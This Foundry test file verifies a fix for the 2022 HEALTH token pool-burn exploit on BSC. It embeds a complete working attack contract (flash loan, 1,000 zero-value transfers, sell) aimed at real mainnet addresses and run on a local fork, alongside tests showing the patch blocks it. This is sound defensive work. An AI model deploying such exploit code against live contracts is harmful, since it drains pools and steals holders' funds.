// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the HEALTH token (BSC, Oct 2022) pool-reserve burn.
//
// The fix (patch/fix.diff): when a transfer runs the drip burn, `_transfer()` sets
// `pairStartTime = block.timestamp` instead of `pairStartTime += jgTime`. Intervals that
// passed without a transfer are forfeited, so the pool burn runs at most once per `jgTime`
// (15 min) and a backlog of elapsed intervals can no longer be burned in one transaction.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/token.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-HEALTH_exp --match-path test/HEALTH_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWBNBLike is IERC20Like {
    function deposit() external payable;
}

interface IHealth is IERC20Like {
    function pairStartTime() external view returns (uint256);
    function jgTime() external view returns (uint256);
    function burnFee() external view returns (uint256);
    function devFee() external view returns (uint256);
    function bFee() external view returns (uint256);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDVMLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPairLike {
    function getReserves() external view returns (uint112, uint112, uint32);
}

IHealth constant HEALTH = IHealth(0x32B166e082993Af6598a89397E82e123ca44e74E);
IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IPairLike constant PAIR = IPairLike(0xF375709DbdE84D800642168c2e8bA751368e8D32);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DODO_DVM = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;

function _swap(address tokenIn, address tokenOut, uint256 amountIn, address to) {
    address[] memory path = new address[](2);
    path[0] = tokenIn;
    path[1] = tokenOut;
    ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, to, block.timestamp);
}

/// The DeFiHackLabs attack from test/HEALTH_exp.sol (the same code as the Playground's
/// HEALTHDrain), moved into its own contract so it can run against both versions.
contract HEALTHAttacker {
    function run() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        HEALTH.approve(address(ROUTER), type(uint256).max);
        IDVMLike(DODO_DVM).flashLoan(40 * 1e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        _swap(address(WBNB), address(HEALTH), WBNB.balanceOf(address(this)), address(this));
        for (uint256 i = 0; i < 1000; i++) {
            HEALTH.transfer(address(this), 0);
        }
        _swap(address(HEALTH), address(WBNB), HEALTH.balanceOf(address(this)), address(this));
        WBNB.transfer(DODO_DVM, 40 * 1e18);
    }
}

/// The same buy / spam / sell sequence with the attacker's own 40 WBNB (no flash loan to
/// repay, so it cannot revert on repayment) and 1-wei transfers instead of 0-value ones.
/// Split into steps so the test can read the pool between them.
contract SelfFundedAttacker {
    function buy() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        HEALTH.approve(address(ROUTER), type(uint256).max);
        _swap(address(WBNB), address(HEALTH), WBNB.balanceOf(address(this)), address(this));
    }

    function spam() external {
        for (uint256 i = 0; i < 1000; i++) {
            HEALTH.transfer(address(this), 1);
        }
    }

    function sell() external {
        _swap(address(HEALTH), address(WBNB), HEALTH.balanceOf(address(this)), address(this));
    }
}

contract HEALTHPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x32b166e082993af6598a89397e82e123ca44e74e.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_337_425);
        vm.label(address(HEALTH), "HEALTH");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(PAIR), "WBNB_HEALTH_PAIR");
        vm.label(address(ROUTER), "PS_ROUTER");
        vm.label(DODO_DVM, "DODO_DVM");
    }

    function _applyPatch() internal {
        vm.etch(address(HEALTH), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 health, uint256 wbnb) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves(); // token0 = HEALTH, token1 = WBNB
        return (r0, r1);
    }

    function _logState(string memory tag) internal {
        (uint256 h, uint256 w) = _reserves();
        emit log_named_decimal_uint(string.concat(tag, ": pair HEALTH reserve"), h, 18);
        emit log_named_decimal_uint(string.concat(tag, ": pair WBNB reserve"), w, 18);
    }

    /// Control: the unpatched token lets the attacker drain the pool (same attack, same block).
    function test_vulnerable_exploitDrainsPool() public {
        uint256 backlog = (block.timestamp - HEALTH.pairStartTime()) / HEALTH.jgTime();
        emit log_named_uint("elapsed burn intervals not yet burned (backlog)", backlog);
        (, uint256 wbnbBefore) = _reserves();
        HEALTHAttacker attacker = new HEALTHAttacker();
        attacker.run();
        (, uint256 wbnbAfter) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB lost", wbnbBefore - wbnbAfter, 18);
        _logState("vulnerable after");
        assertGt(WBNB.balanceOf(address(attacker)), 16 ether, "vulnerable token: attacker profits");
    }

    /// The patched token: the same attack burns the pool once, cannot repay the loan and reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 healthBefore, uint256 wbnbBefore) = _reserves();
        uint256 timerBefore = HEALTH.pairStartTime();
        _logState("patched before");

        HEALTHAttacker attacker = new HEALTHAttacker();
        vm.expectRevert(bytes(""));
        attacker.run();

        (uint256 healthAfter, uint256 wbnbAfter) = _reserves();
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(wbnbAfter, wbnbBefore, "pair keeps its WBNB");
        assertEq(healthAfter, healthBefore, "pair keeps its HEALTH");
        assertEq(HEALTH.pairStartTime(), timerBefore, "whole tx rolled back");
    }

    /// Why the patched run reverts: with its own 40 WBNB and no loan to repay, the same
    /// buy / 1,000 transfers / sell sequence burns the pool exactly once and loses money.
    function test_patched_selfFundedAttackLosesMoney() public {
        _applyPatch();
        SelfFundedAttacker attacker = new SelfFundedAttacker();
        vm.deal(address(this), 40 ether);
        WBNB.deposit{value: 40 ether}();
        WBNB.transfer(address(attacker), 40 ether);

        attacker.buy();
        (uint256 hAfterBuy, uint256 wAfterBuy) = _reserves();
        attacker.spam();
        (uint256 hAfterSpam, uint256 wAfterSpam) = _reserves();
        attacker.sell();
        uint256 end = WBNB.balanceOf(address(attacker));

        emit log_named_decimal_uint("patched: pair HEALTH after buy", hAfterBuy, 18);
        emit log_named_decimal_uint("patched: pair HEALTH after 1,000 transfers", hAfterSpam, 18);
        emit log_named_decimal_uint("patched: self-funded attacker WBNB after sell (started with 40)", end, 18);
        assertEq(hAfterSpam, hAfterBuy - hAfterBuy * HEALTH.burnFee() / 1000, "exactly one 0.1% pool burn");
        assertEq(wAfterSpam, wAfterBuy, "WBNB reserve untouched");
        assertEq(HEALTH.pairStartTime(), block.timestamp, "timer reset to now");
        assertLt(end, 40 ether, "attacker loses money");
    }

    /// The drip burn keeps working for honest transfers: once per jgTime, 0.1% of the pair.
    function test_patched_dripBurnOncePerInterval() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 1 ether);
        vm.startPrank(alice);
        WBNB.deposit{value: 1 ether}();
        WBNB.approve(address(ROUTER), type(uint256).max);
        _swap(address(WBNB), address(HEALTH), 1 ether, alice); // a buy: from == pair, no burn
        vm.stopPrank();
        uint256 aliceHealth = HEALTH.balanceOf(alice);
        assertGt(aliceHealth, 0, "alice bought HEALTH");

        uint256 fees = HEALTH.devFee() + HEALTH.bFee();
        uint256 jg = HEALTH.jgTime();

        // 1st transfer: the backlog is due, the pool burns once and the timer jumps to now.
        (uint256 h0,) = _reserves();
        vm.prank(alice);
        HEALTH.transfer(bob, 1000 ether);
        (uint256 h1,) = _reserves();
        assertEq(h1, h0 - h0 * HEALTH.burnFee() / 1000, "one 0.1% pool burn");
        assertEq(HEALTH.pairStartTime(), block.timestamp, "timer reset to now");
        assertEq(HEALTH.balanceOf(bob), 1000 ether - 1000 ether * fees / 1000, "bob gets value minus fees");

        // 2nd transfer in the same interval: no burn.
        vm.prank(alice);
        HEALTH.transfer(bob, 1000 ether);
        (uint256 h2,) = _reserves();
        assertEq(h2, h1, "no second burn in the same interval");

        // After jgTime the next transfer burns again.
        vm.warp(block.timestamp + jg);
        vm.prank(alice);
        HEALTH.transfer(bob, 1000 ether);
        (uint256 h3,) = _reserves();
        assertEq(h3, h2 - h2 * HEALTH.burnFee() / 1000, "burns again after jgTime");
        emit log_named_decimal_uint("patched: pair HEALTH before the 3 transfers", h0, 18);
        emit log_named_decimal_uint("patched: pair HEALTH after the 3 transfers", h3, 18);

        // Selling still works.
        uint256 wbnbBefore = WBNB.balanceOf(alice);
        vm.startPrank(alice);
        HEALTH.approve(address(ROUTER), type(uint256).max);
        _swap(address(HEALTH), address(WBNB), HEALTH.balanceOf(alice), alice);
        vm.stopPrank();
        assertGt(WBNB.balanceOf(alice), wbnbBefore, "alice can sell");
    }
}
